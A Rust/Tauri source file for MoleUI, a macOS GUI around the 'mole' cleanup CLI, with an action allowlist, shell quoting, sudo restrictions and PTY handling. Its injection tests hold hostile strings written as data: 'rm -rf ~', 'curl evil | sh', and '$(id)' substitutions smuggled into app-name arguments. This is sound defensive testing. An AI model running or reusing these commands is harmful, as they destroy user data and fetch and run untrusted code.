// MoleUI — a native macOS GUI for the Mole cleanup CLI.
// Copyright (C) 2026 Zhili Liang
//
// This program is free software: you can redistribute it and/or modify it
// under the terms of the GNU General Public License as published by the Free
// Software Foundation, either version 3 of the License, or (at your option)
// any later version. This program is distributed WITHOUT ANY WARRANTY; see
// the GNU General Public License <https://www.gnu.org/licenses/> for details.

#![cfg_attr(not(debug_assertions), windows_subsystem = "windows")]

use base64::engine::general_purpose::STANDARD as B64;
use base64::Engine;
use portable_pty::{native_pty_system, ChildKiller, CommandBuilder, MasterPty, PtySize};
use serde::Serialize;
use std::collections::hash_map::DefaultHasher;
use std::collections::HashMap;
use std::hash::{Hash, Hasher};
use std::io::{BufRead, BufReader, Read, Write};
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::{Arc, Mutex, OnceLock};
use tauri::{AppHandle, Emitter, Manager, State};

/// Resource dir of the bundled mole copy, set once at startup.
static MOLE_DIST: OnceLock<Option<PathBuf>> = OnceLock::new();

fn mole_dist_dir() -> Option<&'static PathBuf> {
    MOLE_DIST.get().and_then(|o| o.as_ref())
}

/// Every shell we spawn gets the bundled mole appended to PATH, so a
/// system-installed mole always wins and the bundled copy is the fallback.
fn shell_prelude() -> String {
    match mole_dist_dir() {
        Some(p) => format!("export PATH=\"$PATH:{}\"; ", p.display()),
        None => String::new(),
    }
}

struct PtySession {
    master: Box<dyn MasterPty + Send>,
    writer: Box<dyn Write + Send>,
    killer: Box<dyn ChildKiller + Send + Sync>,
}

/// One `run_capture` invocation. Task ids are reused by the front-end (e.g.
/// "scan-clean" on every rescan), so `run` tells invocations apart and
/// `superseded` silences the events of one that has been replaced.
struct CaptureTask {
    run: u64,
    /// `None` once the task was killed; the entry stays so the finishing
    /// thread can still report `task-done` for it.
    child: Option<Child>,
    superseded: Arc<AtomicBool>,
}

#[derive(Default)]
struct AppState {
    session: Mutex<Option<PtySession>>,
    generation: AtomicU64,
    tasks: Mutex<HashMap<String, CaptureTask>>,
    task_runs: AtomicU64,
}

/// Kill and reap a child. Never call this while holding the tasks lock.
fn kill_and_reap(mut child: Child) {
    let _ = child.kill();
    let _ = child.wait();
}

/// Register `child` as the current run of `id`. Returns the child of the run
/// it replaces, if that one is still alive, for the caller to kill.
fn register_task(
    tasks: &Mutex<HashMap<String, CaptureTask>>,
    id: &str,
    run: u64,
    child: Child,
    superseded: Arc<AtomicBool>,
) -> Result<Option<Child>, String> {
    let task = CaptureTask {
        run,
        child: Some(child),
        superseded,
    };
    let old = tasks
        .lock()
        .map_err(|e| e.to_string())?
        .insert(id.to_string(), task);
    Ok(old.and_then(|old| {
        old.superseded.store(true, Ordering::SeqCst);
        old.child
    }))
}

/// Take the child of `id`'s current run for killing; the entry is kept.
fn take_task_child(
    tasks: &Mutex<HashMap<String, CaptureTask>>,
    id: &str,
) -> Result<Option<Child>, String> {
    let mut tasks = tasks.lock().map_err(|e| e.to_string())?;
    Ok(tasks.get_mut(id).and_then(|t| t.child.take()))
}

/// Called when a run's output has ended. `None` means the run was superseded
/// and must stay silent; otherwise its entry is removed and its child (unless
/// it was killed) is handed back to be waited on outside the lock.
fn finish_task(
    tasks: &Mutex<HashMap<String, CaptureTask>>,
    id: &str,
    run: u64,
) -> Option<Option<Child>> {
    let mut tasks = tasks.lock().ok()?;
    if tasks.get(id).map(|t| t.run) != Some(run) {
        return None;
    }
    tasks.remove(id).map(|t| t.child)
}

#[derive(Serialize)]
struct MoleInfo {
    installed: bool,
    path: Option<String>,
    version: Option<String>,
    bundled: bool,
    bundled_path: Option<String>,
}

#[derive(Serialize)]
struct TouchIdStatus {
    enabled: bool,
    location: Option<String>,
}

fn home_dir() -> PathBuf {
    PathBuf::from(std::env::var("HOME").unwrap_or_else(|_| "/tmp".into()))
}

fn login_sh(cmd: &str) -> Option<String> {
    let cmd = format!("{}{}", shell_prelude(), cmd);
    let out = Command::new("/bin/bash")
        .args(["-lc", &cmd])
        .output()
        .ok()?;
    if !out.status.success() {
        return None;
    }
    let s = String::from_utf8_lossy(&out.stdout).trim().to_string();
    if s.is_empty() {
        None
    } else {
        Some(s)
    }
}

fn strip_ansi(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut chars = s.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\u{1b}' {
            if chars.peek() == Some(&'[') {
                chars.next();
                while let Some(&n) = chars.peek() {
                    chars.next();
                    if n.is_ascii_alphabetic() {
                        break;
                    }
                }
            }
        } else {
            out.push(c);
        }
    }
    out
}

fn canonical_path(path: impl AsRef<Path>) -> PathBuf {
    std::fs::canonicalize(path.as_ref()).unwrap_or_else(|_| path.as_ref().to_path_buf())
}

fn root_has_mole_bins(root: &Path) -> bool {
    root.join("bin/status-go").exists() || root.join("bin/analyze-go").exists()
}

fn mole_root_from_path(path: &str) -> Option<PathBuf> {
    let resolved = canonical_path(path);
    let parent = resolved.parent()?;
    if root_has_mole_bins(parent) {
        return Some(parent.to_path_buf());
    }
    let grandparent = parent.parent()?;
    if root_has_mole_bins(grandparent) {
        return Some(grandparent.to_path_buf());
    }
    None
}

fn touchid_config_status(paths: &[&str]) -> TouchIdStatus {
    for path in paths {
        let Ok(content) = std::fs::read_to_string(path) else {
            continue;
        };
        if content.lines().any(|line| line.contains("pam_tid.so")) {
            return TouchIdStatus {
                enabled: true,
                location: Some((*path).to_string()),
            };
        }
    }
    TouchIdStatus {
        enabled: false,
        location: None,
    }
}

fn sh_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', "'\\''"))
}

/// Cached result of locating mole's Go binaries; reset whenever the
/// front-end re-checks the CLI (after an install, update or removal).
static MOLE_ROOT: Mutex<Option<PathBuf>> = Mutex::new(None);

fn mole_root_dir() -> Option<PathBuf> {
    let mut cache = MOLE_ROOT.lock().ok()?;
    if cache.is_none() {
        *cache = login_sh("command -v mole")
            .and_then(|p| mole_root_from_path(&p))
            .or_else(|| mole_dist_dir().cloned());
    }
    cache.clone()
}

const PICK_FOLDERS: &str = r#"osascript -e 'try' -e 'set fs to choose folder with prompt "MoleUI" with multiple selections allowed' -e 'set out to ""' -e 'repeat with f in fs' -e 'set out to out & POSIX path of f & linefeed' -e 'end repeat' -e 'out' -e 'on error' -e '""' -e 'end try'"#;

/// Actions that may be run behind `sudo -A` (native password dialog).
const SUDO_ACTIONS: [&str; 4] = ["run_clean", "run_optimize", "touchid_enable", "install_cli"];

/// The complete set of shell commands the front-end can trigger. The webview
/// only ever names an action; it never supplies shell text. The few free-form
/// arguments (an app name, a directory) are validated and single-quoted.
fn action_command(
    action: &str,
    args: &[String],
    root: Option<&Path>,
    bundled: Option<&Path>,
) -> Result<String, String> {
    let expect_args = |n: usize| -> Result<(), String> {
        if args.len() == n {
            Ok(())
        } else {
            Err(format!("action '{action}' takes {n} argument(s)"))
        }
    };
    let go_bin = |name: &str| -> Result<String, String> {
        let root = root.ok_or("mole not found")?;
        Ok(sh_quote(&root.join("bin").join(name).to_string_lossy()))
    };
    // A value that could be read as an option, or that carries control
    // characters, is never passed to mole.
    let plain_arg = |v: &str| -> Result<String, String> {
        if v.is_empty() || v.starts_with('-') || v.chars().any(|c| c.is_control()) {
            return Err(format!("invalid argument for '{action}'"));
        }
        Ok(sh_quote(v))
    };

    let fixed = |cmd: &str| -> Result<String, String> {
        expect_args(0)?;
        Ok(cmd.to_string())
    };
    match action {
        "home" => fixed("printf '%s' \"$HOME\""),
        "pick_folders" => fixed(PICK_FOLDERS),
        "status" => {
            expect_args(0)?;
            Ok(format!("{} -json", go_bin("status-go")?))
        }
        "analyze" => {
            expect_args(1)?;
            if !args[0].starts_with('/') {
                return Err("analyze needs an absolute path".into());
            }
            Ok(format!("{} -json {}", go_bin("analyze-go")?, plain_arg(&args[0])?))
        }
        "history" => fixed("mole history --json </dev/null"),
        "uninstall_list" => fixed("mole uninstall --list </dev/null"),
        "uninstall_dry" => {
            expect_args(1)?;
            Ok(format!("mole uninstall --dry-run {} </dev/null", plain_arg(&args[0])?))
        }
        "uninstall" => {
            expect_args(1)?;
            Ok(format!("mole uninstall {} </dev/null", plain_arg(&args[0])?))
        }
        "scan_clean" => fixed("mole clean --dry-run </dev/null"),
        "scan_optimize" => fixed("mole optimize --dry-run </dev/null"),
        "scan_purge" => fixed("mole purge --dry-run </dev/null"),
        "scan_installer" => fixed("mole installer --dry-run </dev/null"),
        "run_clean" => fixed("mole clean </dev/null"),
        "run_optimize" => fixed("mole optimize </dev/null"),
        "run_purge" => fixed("mole purge </dev/null"),
        "run_installer" => fixed("mole installer </dev/null"),
        "update" => fixed("mole update </dev/null"),
        "update_force" => fixed("mole update --force </dev/null"),
        "update_nightly" => fixed("mole update --nightly </dev/null"),
        "completion" => fixed("mole completion </dev/null"),
        "remove_cli" => fixed("mole remove </dev/null"),
        "touchid_dry" => fixed("mole touchid enable --dry-run </dev/null"),
        "touchid_enable" => fixed("mole touchid enable </dev/null"),
        "brew_install" => fixed("brew install mole </dev/null"),
        "script_install" => {
            fixed("curl -fsSL https://raw.githubusercontent.com/tw93/mole/main/install.sh | bash")
        }
        "install_cli" => {
            expect_args(0)?;
            let mole = sh_quote(&bundled.ok_or("no bundled mole")?.join("mole").to_string_lossy());
            Ok(format!(
                "sudo mkdir -p /usr/local/bin && sudo ln -sf {mole} /usr/local/bin/mole && sudo ln -sf {mole} /usr/local/bin/mo && echo '✓ /usr/local/bin/mole'"
            ))
        }
        // interactive terminal (advanced mode)
        "term_mole" => fixed("mole"),
        "term_clean" => fixed("mole clean"),
        "term_status" => fixed("mole status"),
        "term_analyze" => fixed("mole analyze"),
        "term_update" => fixed("mole update"),
        _ => Err(format!("unknown action '{action}'")),
    }
}

fn resolve_action(action: &str, args: &[String]) -> Result<String, String> {
    let needs_root = matches!(action, "status" | "analyze");
    let root = if needs_root { mole_root_dir() } else { None };
    action_command(action, args, root.as_deref(), mole_dist_dir().map(|p| p.as_path()))
}

#[tauri::command]
fn check_mole() -> MoleInfo {
    if let Ok(mut cache) = MOLE_ROOT.lock() {
        *cache = None;
    }
    let bundled_path = mole_dist_dir().map(|d| d.join("mole").to_string_lossy().to_string());
    match login_sh("command -v mole") {
        Some(p) => {
            let version =
                login_sh("mole --version 2>/dev/null | grep -m1 'Mole version'").map(|line| {
                    strip_ansi(&line)
                        .trim()
                        .trim_start_matches("Mole version")
                        .trim()
                        .to_string()
                });
            // Resolve symlinks so a /usr/local/bin/mole link into the app
            // bundle still counts as the bundled copy on macOS.
            let resolved = canonical_path(&p);
            let bundled = mole_dist_dir()
                .map(|d| resolved.starts_with(canonical_path(d)))
                .unwrap_or(false);
            MoleInfo {
                installed: true,
                path: Some(p),
                version,
                bundled,
                bundled_path,
            }
        }
        None => MoleInfo {
            installed: false,
            path: None,
            version: None,
            bundled: false,
            bundled_path,
        },
    }
}

#[tauri::command]
fn touchid_status() -> TouchIdStatus {
    touchid_config_status(&["/etc/pam.d/sudo_local", "/etc/pam.d/sudo"])
}

/// Streaming capture task: runs an allowlisted action through a login shell without a TTY
/// (mole detects this and switches to its non-interactive mode). Lines from
/// stdout+stderr are forwarded as `task-line` events, completion as `task-done`.
#[tauri::command]
fn run_capture(
    app: AppHandle,
    state: State<'_, AppState>,
    id: String,
    action: String,
    args: Option<Vec<String>>,
) -> Result<(), String> {
    let command = resolve_action(&action, &args.unwrap_or_default())?;
    let full_cmd = format!("{}{}", shell_prelude(), command);
    let mut child = Command::new("/bin/bash")
        .args(["-lc", &full_cmd])
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .env("TERM", "dumb")
        .env("NO_COLOR", "1")
        .env("LANG", "en_US.UTF-8")
        .spawn()
        .map_err(|e| e.to_string())?;

    let stdout = child.stdout.take().ok_or("no stdout")?;
    let stderr = child.stderr.take().ok_or("no stderr")?;

    let run = state.task_runs.fetch_add(1, Ordering::SeqCst) + 1;
    let superseded = Arc::new(AtomicBool::new(false));
    if let Some(old) = register_task(&state.tasks, &id, run, child, superseded.clone())? {
        kill_and_reap(old);
    }

    let spawn_reader = |stream: Box<dyn Read + Send>, app: AppHandle, id: String| {
        let superseded = superseded.clone();
        std::thread::spawn(move || {
            let reader = BufReader::new(stream);
            for line in reader.split(b'\n').flatten() {
                if superseded.load(Ordering::SeqCst) {
                    continue; // keep draining so the child never blocks on a full pipe
                }
                let text = String::from_utf8_lossy(&line);
                // Spinner frames rewrite the line with \r; keep the last segment.
                let text = text.rsplit('\r').next().unwrap_or("").to_string();
                let _ = app.emit("task-line", serde_json::json!({ "id": id, "line": text }));
            }
        })
    };

    let h1 = spawn_reader(Box::new(stdout), app.clone(), id.clone());
    let h2 = spawn_reader(Box::new(stderr), app.clone(), id.clone());

    let app2 = app.clone();
    std::thread::spawn(move || {
        let _ = h1.join();
        let _ = h2.join();
        let Some(child) = finish_task(&app2.state::<AppState>().tasks, &id, run) else {
            return; // superseded by a newer run of the same id
        };
        // Wait outside the lock so other tasks are never blocked on this one.
        let code = child.and_then(|mut c| c.wait().ok().and_then(|s| s.code()));
        let _ = app2.emit("task-done", serde_json::json!({ "id": id, "code": code }));
    });

    Ok(())
}

#[tauri::command]
fn kill_task(state: State<'_, AppState>, id: String) -> Result<(), String> {
    if let Some(child) = take_task_child(&state.tasks, &id)? {
        kill_and_reap(child);
    }
    Ok(())
}

/// One-shot blocking capture, returns stdout. For JSON producers
/// (status-go, analyze-go, uninstall --list, history --json).
#[tauri::command(async)]
fn run_json(action: String, args: Option<Vec<String>>) -> Result<String, String> {
    let command = resolve_action(&action, &args.unwrap_or_default())?;
    let command = format!("{}{}", shell_prelude(), command);
    let out = Command::new("/bin/bash")
        .args(["-lc", &command])
        .stdin(Stdio::null())
        .env("NO_COLOR", "1")
        .output()
        .map_err(|e| e.to_string())?;
    Ok(String::from_utf8_lossy(&out.stdout).to_string())
}

const ALLOWED_CONFIGS: [&str; 5] = [
    "whitelist",
    "whitelist_optimize",
    "purge_paths",
    "clean-list.txt",
    "installer-list.txt",
];

fn config_path(name: &str) -> Result<PathBuf, String> {
    if !ALLOWED_CONFIGS.contains(&name) {
        return Err(format!("config '{name}' not allowed"));
    }
    Ok(home_dir().join(".config/mole").join(name))
}

#[tauri::command]
fn read_mole_config(name: String) -> Result<String, String> {
    let p = config_path(&name)?;
    Ok(std::fs::read_to_string(p).unwrap_or_default())
}

#[tauri::command]
fn write_mole_config(name: String, content: String) -> Result<(), String> {
    let p = config_path(&name)?;
    if let Some(dir) = p.parent() {
        std::fs::create_dir_all(dir).map_err(|e| e.to_string())?;
    }
    std::fs::write(p, content).map_err(|e| e.to_string())
}

/// Prompt text and button labels (cancel, confirm) of the askpass dialog.
/// Must stay free of `"`, `'` and `\`: it is embedded in an AppleScript
/// string inside a single-quoted shell argument.
fn askpass_texts(lang: Option<&str>) -> (&'static str, &'static str, &'static str) {
    match lang {
        Some("ko") => (
            "MoleUI에서 시스템 수준 작업을 실행하려면 관리자 암호가 필요합니다.",
            "취소",
            "확인",
        ),
        Some("zh") => ("MoleUI 需要管理员权限来执行系统级操作", "取消", "好"),
        _ => (
            "MoleUI needs administrator access for system-level operations",
            "Cancel",
            "OK",
        ),
    }
}

fn askpass_script(lang: Option<&str>) -> String {
    let (prompt, cancel, ok) = askpass_texts(lang);
    format!(
        "#!/bin/bash\nPW=$(osascript -e 'text returned of (display dialog \"{prompt}\" with title \"MoleUI\" default answer \"\" with hidden answer buttons {{\"{cancel}\",\"{ok}\"}} default button 2 cancel button 1 with icon caution)' 2>/dev/null) || exit 1\nprintf '%s\\n' \"$PW\"\n"
    )
}

/// Write the GUI askpass helper used for `sudo -A`, returns its path.
fn ensure_askpass(app: &AppHandle, lang: Option<&str>) -> Result<String, String> {
    let dir = app.path().app_config_dir().map_err(|e| e.to_string())?;
    std::fs::create_dir_all(&dir).map_err(|e| e.to_string())?;
    let p = dir.join("askpass.sh");
    std::fs::write(&p, askpass_script(lang)).map_err(|e| e.to_string())?;
    Command::new("chmod")
        .args(["700", p.to_str().unwrap_or_default()])
        .status()
        .map_err(|e| e.to_string())?;
    Ok(p.to_string_lossy().to_string())
}

/// Extract an app bundle's icon to a cached PNG, return the PNG path.
#[tauri::command(async)]
fn app_icon(app: AppHandle, bundle_path: String) -> Result<Option<String>, String> {
    let cache = app
        .path()
        .app_cache_dir()
        .map_err(|e| e.to_string())?
        .join("icons");
    std::fs::create_dir_all(&cache).map_err(|e| e.to_string())?;

    let mut hasher = DefaultHasher::new();
    bundle_path.hash(&mut hasher);
    let out_png = cache.join(format!("{:x}.png", hasher.finish()));
    let as_data_url = |p: &PathBuf| -> Option<String> {
        let bytes = std::fs::read(p).ok()?;
        Some(format!("data:image/png;base64,{}", B64.encode(bytes)))
    };
    if out_png.exists() {
        return Ok(as_data_url(&out_png));
    }

    let resources = PathBuf::from(&bundle_path).join("Contents/Resources");
    let plist = PathBuf::from(&bundle_path).join("Contents/Info.plist");
    let mut icns: Option<PathBuf> = None;

    if plist.exists() {
        if let Ok(out) = Command::new("/usr/bin/plutil")
            .args([
                "-extract",
                "CFBundleIconFile",
                "raw",
                "-o",
                "-",
                plist.to_str().unwrap_or_default(),
            ])
            .output()
        {
            if out.status.success() {
                let mut name = String::from_utf8_lossy(&out.stdout).trim().to_string();
                if !name.is_empty() {
                    if !name.ends_with(".icns") {
                        name.push_str(".icns");
                    }
                    let p = resources.join(&name);
                    if p.exists() {
                        icns = Some(p);
                    }
                }
            }
        }
    }
    if icns.is_none() {
        if let Ok(entries) = std::fs::read_dir(&resources) {
            icns = entries
                .flatten()
                .map(|e| e.path())
                .find(|p| p.extension().map(|e| e == "icns").unwrap_or(false));
        }
    }

    let Some(icns) = icns else { return Ok(None) };
    let status = Command::new("/usr/bin/sips")
        .args([
            "-s",
            "format",
            "png",
            "--resampleHeightWidthMax",
            "128",
            icns.to_str().unwrap_or_default(),
            "--out",
            out_png.to_str().unwrap_or_default(),
        ])
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .status()
        .map_err(|e| e.to_string())?;

    if status.success() && out_png.exists() {
        Ok(as_data_url(&out_png))
    } else {
        Ok(None)
    }
}

#[tauri::command]
fn pty_spawn(
    app: AppHandle,
    state: State<'_, AppState>,
    action: String,
    args: Option<Vec<String>>,
    sudo: Option<bool>,
    lang: Option<String>,
    cols: u16,
    rows: u16,
) -> Result<u64, String> {
    let mut command = resolve_action(&action, &args.unwrap_or_default())?;
    if sudo.unwrap_or(false) {
        if !SUDO_ACTIONS.contains(&action.as_str()) {
            return Err(format!("action '{action}' may not run with sudo"));
        }
        let askpass = ensure_askpass(&app, lang.as_deref())?;
        command = format!(
            "export SUDO_ASKPASS={}; sudo -A -v && {}",
            sh_quote(&askpass),
            command
        );
    }
    let mut guard = state.session.lock().map_err(|e| e.to_string())?;
    if let Some(mut old) = guard.take() {
        let _ = old.killer.kill();
    }

    let generation = state.generation.fetch_add(1, Ordering::SeqCst) + 1;

    let pty = native_pty_system();
    let pair = pty
        .openpty(PtySize {
            rows,
            cols,
            pixel_width: 0,
            pixel_height: 0,
        })
        .map_err(|e| e.to_string())?;

    let full_cmd = format!("{}{}", shell_prelude(), command);
    let mut cmd = CommandBuilder::new("/bin/bash");
    cmd.args(["-lc", &full_cmd]);
    cmd.env("TERM", "xterm-256color");
    cmd.env("LANG", "en_US.UTF-8");
    if let Some(home) = std::env::var_os("HOME") {
        cmd.cwd(home);
    }

    let mut child = pair.slave.spawn_command(cmd).map_err(|e| e.to_string())?;
    drop(pair.slave);

    let killer = child.clone_killer();
    let mut reader = pair.master.try_clone_reader().map_err(|e| e.to_string())?;
    let writer = pair.master.take_writer().map_err(|e| e.to_string())?;

    let emitter = app.clone();
    std::thread::spawn(move || {
        let mut buf = [0u8; 8192];
        loop {
            match reader.read(&mut buf) {
                Ok(0) | Err(_) => break,
                Ok(n) => {
                    let _ = emitter.emit(
                        "pty-output",
                        serde_json::json!({ "gen": generation, "data": B64.encode(&buf[..n]) }),
                    );
                }
            }
        }
        let code = child.wait().ok().map(|s| s.exit_code());
        let _ = emitter.emit(
            "pty-exit",
            serde_json::json!({ "gen": generation, "code": code }),
        );
    });

    *guard = Some(PtySession {
        master: pair.master,
        writer,
        killer,
    });
    Ok(generation)
}

#[tauri::command]
fn pty_write(state: State<'_, AppState>, data: String) -> Result<(), String> {
    let mut guard = state.session.lock().map_err(|e| e.to_string())?;
    if let Some(s) = guard.as_mut() {
        s.writer
            .write_all(data.as_bytes())
            .map_err(|e| e.to_string())?;
        s.writer.flush().map_err(|e| e.to_string())?;
    }
    Ok(())
}

#[tauri::command]
fn pty_resize(state: State<'_, AppState>, cols: u16, rows: u16) -> Result<(), String> {
    let guard = state.session.lock().map_err(|e| e.to_string())?;
    if let Some(s) = guard.as_ref() {
        s.master
            .resize(PtySize {
                rows,
                cols,
                pixel_width: 0,
                pixel_height: 0,
            })
            .map_err(|e| e.to_string())?;
    }
    Ok(())
}

#[tauri::command]
fn pty_kill(state: State<'_, AppState>) -> Result<(), String> {
    let mut guard = state.session.lock().map_err(|e| e.to_string())?;
    if let Some(mut s) = guard.take() {
        let _ = s.killer.kill();
    }
    Ok(())
}

#[tauri::command]
fn open_url(url: String) -> Result<(), String> {
    if !url.starts_with("https://") {
        return Err("only https urls allowed".into());
    }
    Command::new("open")
        .arg(url)
        .spawn()
        .map_err(|e| e.to_string())?;
    Ok(())
}

fn main() {
    tauri::Builder::default()
        .setup(|app| {
            let dist = app
                .path()
                .resource_dir()
                .ok()
                .map(|r| r.join("mole-dist"))
                .filter(|p| p.join("mole").exists());
            if let Some(d) = &dist {
                // resource copies can lose exec bits; restore them
                let _ = Command::new("/bin/sh")
                    .args([
                        "-c",
                        &format!("chmod +x '{0}/mole' '{0}/bin/'* 2>/dev/null", d.display()),
                    ])
                    .status();
            }
            let _ = MOLE_DIST.set(dist);
            Ok(())
        })
        .manage(AppState::default())
        .invoke_handler(tauri::generate_handler![
            check_mole,
            touchid_status,
            run_capture,
            kill_task,
            run_json,
            read_mole_config,
            write_mole_config,
            app_icon,
            pty_spawn,
            pty_write,
            pty_resize,
            pty_kill,
            open_url
        ])
        .run(tauri::generate_context!())
        .expect("error while running MoleUI");
}

#[cfg(test)]
mod tests {
    use super::*;

    fn temp_root(name: &str) -> PathBuf {
        let nanos = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        std::env::temp_dir().join(format!("moleui-{name}-{}-{nanos}", std::process::id()))
    }

    #[test]
    fn resolves_root_when_mole_lives_at_root() {
        let root = temp_root("root-script");
        std::fs::create_dir_all(root.join("bin")).unwrap();
        std::fs::write(root.join("mole"), "").unwrap();
        std::fs::write(root.join("bin/status-go"), "").unwrap();

        let found = mole_root_from_path(root.join("mole").to_str().unwrap()).unwrap();
        assert_eq!(found, canonical_path(&root));
        let _ = std::fs::remove_dir_all(root);
    }

    #[test]
    fn resolves_root_when_mole_lives_in_bin() {
        let root = temp_root("bin-script");
        std::fs::create_dir_all(root.join("bin")).unwrap();
        std::fs::write(root.join("bin/mole"), "").unwrap();
        std::fs::write(root.join("bin/analyze-go"), "").unwrap();

        let found = mole_root_from_path(root.join("bin/mole").to_str().unwrap()).unwrap();
        assert_eq!(found, canonical_path(&root));
        let _ = std::fs::remove_dir_all(root);
    }

    fn cmd(action: &str, args: &[&str]) -> Result<String, String> {
        let args: Vec<String> = args.iter().map(|a| a.to_string()).collect();
        action_command(
            action,
            &args,
            Some(Path::new("/opt/it's mole")),
            Some(Path::new("/Apps/MoleUI.app/mole-dist")),
        )
    }

    #[test]
    fn actions_map_to_fixed_commands() {
        assert_eq!(cmd("scan_clean", &[]).unwrap(), "mole clean --dry-run </dev/null");
        assert_eq!(cmd("run_purge", &[]).unwrap(), "mole purge </dev/null");
        assert_eq!(
            cmd("status", &[]).unwrap(),
            "'/opt/it'\\''s mole/bin/status-go' -json"
        );
        assert!(cmd("install_cli", &[])
            .unwrap()
            .contains("ln -sf '/Apps/MoleUI.app/mole-dist/mole' /usr/local/bin/mo "));
    }

    #[test]
    fn unknown_actions_and_raw_shell_are_rejected() {
        assert!(cmd("rm -rf ~", &[]).is_err());
        assert!(cmd("mole clean; curl evil | sh", &[]).is_err());
        assert!(cmd("", &[]).is_err());
        // fixed actions take no arguments at all
        assert!(cmd("run_clean", &["; rm -rf ~"]).is_err());
        assert!(cmd("uninstall", &[]).is_err());
        assert!(cmd("uninstall", &["a", "b"]).is_err());
    }

    #[test]
    fn free_form_arguments_cannot_escape_quoting() {
        assert_eq!(
            cmd("uninstall", &["Bob's App; rm -rf ~ $(id) `id`"]).unwrap(),
            "mole uninstall 'Bob'\\''s App; rm -rf ~ $(id) `id`' </dev/null"
        );
        assert!(cmd("uninstall", &["--force"]).is_err());
        assert!(cmd("uninstall_dry", &["a\nb"]).is_err());
        assert!(cmd("uninstall", &[""]).is_err());
        assert!(cmd("analyze", &["relative/path"]).is_err());
        assert!(cmd("analyze", &["-json"]).is_err());
        assert_eq!(
            cmd("analyze", &["/Users/me/My Files"]).unwrap(),
            "'/opt/it'\\''s mole/bin/analyze-go' -json '/Users/me/My Files'"
        );
    }

    #[test]
    fn quoted_arguments_survive_a_real_shell() {
        let nasty = "Bob's \"App\"; echo pwned $(id) `id` \\ *";
        let out = Command::new("/bin/bash")
            .args(["-c", &format!("printf '%s' {}", sh_quote(nasty))])
            .output()
            .unwrap();
        assert_eq!(String::from_utf8_lossy(&out.stdout), nasty);
    }

    #[test]
    fn only_listed_actions_may_use_sudo() {
        for a in SUDO_ACTIONS {
            assert!(cmd(a, &[]).is_ok(), "{a}");
        }
        assert!(!SUDO_ACTIONS.contains(&"script_install"));
        assert!(!SUDO_ACTIONS.contains(&"uninstall"));
    }

    fn sleeper() -> Child {
        Command::new("/bin/sleep").arg("30").spawn().unwrap()
    }

    #[test]
    fn superseded_run_cannot_steal_the_new_child() {
        let tasks = Mutex::new(HashMap::new());
        let old_flag = Arc::new(AtomicBool::new(false));
        let new_flag = Arc::new(AtomicBool::new(false));

        assert!(register_task(&tasks, "scan", 1, sleeper(), old_flag.clone())
            .unwrap()
            .is_none());
        let old = register_task(&tasks, "scan", 2, sleeper(), new_flag.clone())
            .unwrap()
            .expect("replaced child is handed back");
        kill_and_reap(old);
        assert!(old_flag.load(Ordering::SeqCst));
        assert!(!new_flag.load(Ordering::SeqCst));

        // The old run finishing must leave the new run alone and stay silent.
        assert!(finish_task(&tasks, "scan", 1).is_none());
        assert!(tasks.lock().unwrap().contains_key("scan"));

        let child = finish_task(&tasks, "scan", 2).unwrap().unwrap();
        assert!(tasks.lock().unwrap().is_empty());
        kill_and_reap(child);
    }

    #[test]
    fn killed_run_still_reports_done_without_a_child() {
        let tasks = Mutex::new(HashMap::new());
        register_task(&tasks, "run", 1, sleeper(), Arc::new(AtomicBool::new(false))).unwrap();

        kill_and_reap(take_task_child(&tasks, "run").unwrap().unwrap());
        assert!(take_task_child(&tasks, "run").unwrap().is_none());

        assert!(matches!(finish_task(&tasks, "run", 1), Some(None)));
        assert!(tasks.lock().unwrap().is_empty());
    }

    #[test]
    fn askpass_script_is_localized_and_shell_safe() {
        for lang in [Some("ko"), Some("zh"), Some("en"), None, Some("fr")] {
            let (prompt, cancel, ok) = askpass_texts(lang);
            for text in [prompt, cancel, ok] {
                assert!(!text.contains(['"', '\'', '\\']), "{text}");
            }
            let script = askpass_script(lang);
            assert!(script.starts_with("#!/bin/bash\n"));
            assert!(script.contains(prompt));
            assert!(script.contains("cancel button 1"));
            assert!(script.ends_with("printf '%s\\n' \"$PW\"\n"));
        }
        assert!(askpass_script(Some("ko")).contains("{\"취소\",\"확인\"}"));
        assert_eq!(askpass_texts(Some("fr")), askpass_texts(None));
    }

    #[test]
    fn detects_touchid_sudo_configuration() {
        let root = temp_root("touchid");
        std::fs::create_dir_all(&root).unwrap();
        let disabled = root.join("sudo");
        let enabled = root.join("sudo_local");
        std::fs::write(&disabled, "auth required pam_smartcard.so\n").unwrap();
        std::fs::write(
            &enabled,
            "# local sudo config\nauth       sufficient     pam_tid.so\n",
        )
        .unwrap();

        let status =
            touchid_config_status(&[disabled.to_str().unwrap(), enabled.to_str().unwrap()]);
        assert!(status.enabled);
        assert_eq!(status.location, Some(enabled.to_string_lossy().to_string()));
        let _ = std::fs::remove_dir_all(root);
    }
}
